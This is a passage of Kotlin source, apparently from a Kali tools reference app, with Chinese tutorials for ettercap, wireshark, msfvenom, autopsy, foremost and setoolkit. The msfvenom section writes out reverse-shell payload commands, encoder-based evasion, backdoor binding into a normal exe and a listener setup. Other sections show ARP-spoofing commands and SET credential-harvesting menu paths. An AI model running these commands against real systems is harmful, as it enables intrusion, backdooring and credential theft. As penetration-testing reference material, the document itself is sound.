Ettercap 是一个综合性的网络嗅探和中间人攻击工具，支持ARP欺骗、DNS欺骗等。

📝 启动方式
ettercap -G              # GUI模式
ettercap -T -q           # 文本模式
ettercap -P list        # 列出插件

📋 常用选项
-T: 文本模式
-G: GUI模式
-q: 静默模式
-M: 中间人攻击模式

📋 攻击模式
arp:remote    # ARP欺骗
dhcp:sniff    # DHCP欺骗
dns_spoof     # DNS欺骗
fullmitm      # 完全中间人

📋 使用流程
# 1. 扫描主机
ettercap -T -p list /192.168.1.1/ /192.168.1.100/

# 2. ARP欺骗
ettercap -T -q -M arp:remote /192.168.1.1// /192.168.1.100//

# 3. 内容过滤
ettercap -T -M filter /192.168.1.1// /192.168.1.100//

📋 过滤器示例
# 替换图片
replace("http://", "http://");

# 注入代码
inject("/path/to/script.js");

# 删除数据
drop();

💡 注意事项
1. 需要root权限
2. 会被检测
3. 仅用于测试"""
            ),
            KaliTool(
                name = "wireshark",
                description = "网络协议分析器",
                category = "嗅探欺骗",
                usage = "wireshark [选项]",
                examples = listOf(
                    "wireshark - 启动GUI",
                    "wireshark -i eth0 -k - 捕获"
                ),
                tutorial = """【Wireshark - 网络协议分析详解】

📖 简介
Wireshark 是功能最强大的网络协议分析器，用于捕获和分析网络流量。

📝 启动方式
wireshark              # GUI
wireshark -i eth0     # 指定网卡
tshark                # 命令行

📋 过滤器类型
捕获过滤器: 捕获时过滤
显示过滤器: 分析时过滤

📋 捕获过滤器语法
# 协议过滤
tcp, udp, icmp, arp, http

# 主机过滤
host 192.168.1.1
src host 192.168.1.1
dst host 192.168.1.1

# 端口过滤
port 80
src port 80
dst port 443

# 逻辑运算符
and, or, not

📋 显示过滤器语法
# 协议过滤
tcp, http, dns

# IP过滤
ip.addr == 192.168.1.1
ip.src == 192.168.1.1
ip.dst == 192.168.1.1

# 端口过滤
tcp.port == 80
udp.port == 53

# HTTP过滤
http.request.method == "GET"
http.response.code == 200

# 字符串过滤
http contains "password"
tcp contains "login"

📋 常用显示过滤器
# TCP三次握手
tcp.flags.syn == 1 and tcp.flags.ack == 1
tcp.flags.fin == 1

# DNS查询
dns

# HTTP请求
http.request

# 聊天记录
sip or rtp

📋 颜色含义
浅绿色: TCP流量
深绿色: HTTP流量
浅蓝色: DNS流量
深蓝色: ICMP
黑色: TCP错误

📋 统计功能
Statistics -> Endpoints
Statistics -> Conversations
Statistics -> HTTP -> Requests"""
            ),
            // ==================== 权限维持 ====================
            KaliTool(
                name = "msfvenom",
                description = "载荷生成工具",
                category = "权限维持",
                usage = "msfvenom [选项]",
                examples = listOf(
                    "msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f exe -o shell.exe",
                    "msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f elf -o shell.elf"
                ),
                tutorial = """【Msfvenom - 载荷生成详解】

📖 简介
msfvenom 是 Metasploit 的载荷生成器，用于创建各种类型的恶意代码。

📝 基本语法
msfvenom -p <payload> <options> -f <format> -o <output>

🎯 常用选项
-p: 载荷选择
-l: 列出模块
-f: 输出格式
-o: 输出文件
-e: 编码器
-i: 编码次数
--platform: 平台
--arch: 架构

📋 常见载荷
# Windows
windows/meterpreter/reverse_tcp
windows/shell_reverse_tcp
windows/x64/meterpreter/reverse_tcp

# Linux
linux/x86/shell_reverse_tcp
linux/x64/shell_reverse_tcp
linux/x86/meterpreter/reverse_tcp

# macOS
osx/x86/shell_reverse_tcp
osx/x64/shell_reverse_tcp

# Android
android/meterpreter/reverse_tcp
android/shell_reverse_tcp

# Web
php/meterpreter/reverse_tcp
java/jsp_shell_reverse_tcp
asp/meterpreter/reverse_tcp

📋 输出格式
exe: Windows可执行文件
elf: Linux可执行文件
macho: macOS可执行文件
apk: Android应用
jar: Java归档
php: PHP脚本
jsp: JSP脚本
asp: ASP脚本
python: Python脚本
raw: 原始数据

📋 编码器
x86/shikata_ga_nai   # 最常用
x86/countdown
x86/fnstenv_mov

📋 示例
# 1. Windows反弹shell
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f exe -o shell.exe

# 2. Linux反弹shell
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f elf -o shell.elf

# 3. Android APK
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f apk -o app.apk

# 4. PHP反弹shell
msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f raw -o shell.php

# 5. 编码后生成
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 -e x86/shikata_ga_nai -i 10 -f exe -o encoded.exe

# 6. 多阶段载荷
msfvenom -p windows/meterpreter/bind_tcp RHOST=192.168.1.100 RPORT=4444 -f exe -o bind.exe

# 7. 捆绑到正常文件
msfvenom -x normal.exe -k -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 -f exe -o backdoor.exe

📋 处理程序配置
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
exploit"""
            ),
            // ==================== 取证分析 ====================
            KaliTool(
                name = "autopsy",
                description = "数字取证和文件恢复工具",
                category = "取证分析",
                usage = "autopsy [选项]",
                examples = listOf(
                    "autopsy - 启动Web界面"
                ),
                tutorial = """【Autopsy - 数字取证详解】

📖 简介
Autopsy 是基于 Sleuth Kit 的图形化数字取证工具，用于分析磁盘镜像和恢复删除文件。

📝 启动
autopsy              # 启动Web服务
http://localhost:9999/autopsy  # 访问

📋 主要功能
# 1. 镜像分析
- 文件系统分析
- 时间线分析
- 数据源分析

# 2. 文件恢复
- 已删除文件恢复
- 隐藏文件检测

# 3. 关键字搜索
- 字符串搜索
- 正则表达式

# 4. 哈希比对
- NIST数据库
- 自定义哈希集

# 5. 报告生成

📋 分析流程
1. 创建新案例
2. 添加磁盘镜像
3. 选择分析模块
4. 执行分析
5. 查看结果
6. 生成报告

📋 常用模块
# 1. Recent Activity
最近活动分析

# 2. Keywords Search
关键字搜索

# 3. Hash Lookup
哈希比对

# 4. File Type Analysis
文件类型分析

# 5. EXIF Parser
图片元数据分析"""
            ),
            KaliTool(
                name = "foremost",
                description = "文件恢复工具",
                category = "取证分析",
                usage = "foremost [选项] -i 镜像文件",
                examples = listOf(
                    "foremost -i disk.img -o output - 恢复文件",
                    "foremost -t jpeg,pdf -i disk.img - 恢复指定类型"
                ),
                tutorial = """【Foremost - 文件恢复详解】

📖 简介
Foremost 是基于文件头和页脚签名来恢复文件的工具，特别适合从磁盘镜像中恢复删除的文件。

📝 基本语法
foremost [-i 输入文件] [选项]

🎯 常用选项
-i: 输入文件（磁盘镜像）
-o: 输出目录
-t: 文件类型
-q: 快速模式
-w: 只写入日志

📋 支持的文件类型
jpg, gif, png, bmp        # 图片
pdf, doc, docx, xls       # 文档
zip, rar, 7z, tar         # 压缩
mp3, mp4, avi, wav        # 媒体
exe, dll, elf             # 可执行文件

📋 使用示例
# 1. 恢复所有类型
foremost -i disk.img -o recovered/

# 2. 只恢复图片
foremost -t jpeg,png,gif -i disk.img -o recovered/

# 3. 恢复文档
foremost -t pdf,doc,docx,xls -i disk.img -o recovered/

# 4. 只搜索，不恢复
foremost -w -i disk.img -o log.txt

# 5. 详细模式
foremost -v -i disk.img -o recovered/

# 6. 指定大小
foremost -s 512 -i disk.img -o recovered/

💡 注意事项
1. 尽快镜像磁盘
2. 不要写入原磁盘
3. 越大文件恢复率越高"""
            ),
            // ==================== 社会工程 ====================
            KaliTool(
                name = "setoolkit",
                description = "社会工程工具包",
                category = "社会工程",
                usage = "setoolkit [选项]",
                examples = listOf(
                    "setoolkit - 启动菜单"
                ),
                tutorial = """【SET - 社会工程工具包详解】

📖 简介
Social-Engineer Toolkit (SET) 是专门用于社会工程攻击的工具集。

📝 启动
setoolkit

📋 主菜单
1. Social-Engineering Attacks    # 社会工程攻击
2. Penetration Testing (Fast-Track) # 渗透测试
3. Third Party Modules           # 第三方模块
4. Update the Social-Engineer Toolkit  # 更新
5. Update SET configuration      # 配置更新
6. Help, Credits, and About     # 帮助

📋 社会工程攻击选项
1. Spear-Phishing Attack Vectors      # 钓鱼攻击
2. Website Attack Vectors             # 网站攻击
3. Infectious Media Generator         # 感染媒体
4. Create a Payload and Listener      # 创建载荷
5. Mass Mailer Attack                 # 群发邮件
6. Arduino-Based Attack Vector        # Arduino攻击
7. SMS Spoofing Attack Vector         # SMS欺骗
8. Wireless Access Point Attack       # 无线AP攻击
9. QRCode Generator Attack            # 二维码攻击
10. Powershell Attack Vectors         # PowerShell攻击

📋 常见攻击方式
# 1. 钓鱼攻击
选择1 -> 3 -> 2（克隆网站）
输入目标URL
配置邮件发送

# 2. Java Applet攻击
选择2 -> 1 -> 4
选择载荷
生成链接

# 3. 凭证收集
选择1 -> 2 -> 3
克隆登录页面
启动监听

# 4. 传播攻击
选择3
生成autorun.inf

💡 防御建议
1. 验证邮件来源
2. 不点击可疑链接
3. 使用双因素认证
4. 定期安全培训"""
            )
        )
    }

    fun getCategories(): List<String> {
        return listOf("全部", "信息收集", "漏洞分析", "密码攻击", "无线攻击", "Web应用", "漏洞利用", "嗅探欺骗", "权限维持", "取证分析", "社会工程")
    }
}
